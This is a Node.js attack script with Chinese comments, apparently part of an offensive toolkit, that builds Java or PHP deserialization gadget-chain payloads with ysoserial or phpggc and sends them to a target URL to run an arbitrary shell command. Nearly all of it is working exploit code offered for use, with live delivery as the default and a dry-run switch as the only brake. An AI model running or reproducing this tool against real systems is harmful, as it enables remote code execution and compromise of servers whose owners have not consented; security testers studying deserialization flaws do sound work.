#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// deser_chain.mjs — 反序列化利用链生成/投递编排（ysoserial / phpggc；缺工具时输出精确命令）
// 用法: node tools/attacks/deser_chain.mjs <url> [--param data] [--gadget CommonsCollections1] [--cmd id] [--jar ysoserial.jar] [--dry-run] [--json]
import { spawnSync } from "node:child_process";
import { existsSync, statSync } from "node:fs";

const args = process.argv.slice(2);
const url = args.find((a) => !a.startsWith("--"));
const jsonMode = args.includes("--json");
const dryRun = args.includes("--dry-run");
const opt = (name, def = "") => { const i = args.indexOf(name); return i >= 0 ? (args[i + 1] || "") : def; };
const param = opt("--param", "data");
const gadget = opt("--gadget", "CommonsCollections1");
const cmd = opt("--cmd", "id");
const jar = opt("--jar", "");
const mode = opt("--mode", "java"); // java | php
if (!url) { console.error("用法: node tools/attacks/deser_chain.mjs <url> [--param data] [--gadget CommonsCollections1] [--cmd id] [--jar ysoserial.jar] [--mode java|php] [--dry-run] [--json]"); process.exit(2); }

const out = { url, param, gadget, cmd, mode, dryRun, generated: false, payloadPreview: "", delivered: false, status: 0, commands: [], note: "" };
let payloadB64 = "";
if (mode === "php") {
  const phpCmd = `php -r 'require "vendor/autoload.php"; echo base64_encode((new \\GuzzleHttp\\Cookie\\FileCookieJar("${cmd}", null))->getCookieByName("x"));'`;
  out.commands.push("phpggc " + gadget + " system '" + cmd + "'");
  out.note = "phpggc 用法：phpggc " + gadget + " system '" + cmd + "' | base64 -w0";
  if (!dryRun) {
    const r = spawnSync("phpggc", [gadget, "system", cmd], { encoding: "utf8", timeout: 30000 });
    if (r.status === 0 && r.stdout) { payloadB64 = r.stdout.trim(); out.generated = true; }
    else out.note += " (phpggc not found or failed: " + String(r.stderr || r.error || "").slice(0, 120) + ")";
  }
} else {
  const ys = "java -jar " + (jar || "ysoserial.jar") + " " + gadget + " '" + cmd + "' | base64 -w0";
  out.commands.push(ys);
  out.note = "ysoserial 用法：" + ys;
  if (!dryRun) {
    if (jar && existsSync(jar)) {
      const r = spawnSync("java", ["-jar", jar, gadget, cmd], { encoding: "utf8", timeout: 60000 });
      if (r.status === 0 && r.stdout) { payloadB64 = Buffer.from(r.stdout, "binary").toString("base64"); out.generated = true; }
      else out.note += " (ysoserial failed: " + String(r.stderr || r.error || "").slice(0, 120) + ")";
    } else {
      out.note += " (ysoserial.jar 未找到：用 --jar <path> 指定)";
    }
  }
}
if (out.generated && payloadB64) {
  out.payloadPreview = payloadB64.slice(0, 80);
  if (!dryRun) {
    try {
      const u = new URL(url);
      u.searchParams.set(param, payloadB64);
      const res = await fetch(u.toString(), { headers: { "user-agent": "Mozilla/5.0" }, signal: AbortSignal.timeout(15000) });
      const text = await res.text();
      out.delivered = true; out.status = res.status;
      out.responsePreview = text.replace(/\s+/g, " ").slice(0, 160);
    } catch (e) { out.note += " (deliver failed: " + String(e.message || e).slice(0, 100) + ")"; }
  } else {
    out.note += " (dry-run：未发送 payload)";
  }
}
if (jsonMode) console.log(JSON.stringify(out, null, 2));
else {
  console.log(`DESER-CHAIN ${url} mode=${mode} gadget=${gadget}`);
  for (const c of out.commands) console.log("  " + c);
  console.log(out.generated ? `  payload=${out.payloadPreview}... delivered=${out.delivered} status=${out.status}` : "  " + out.note);
}
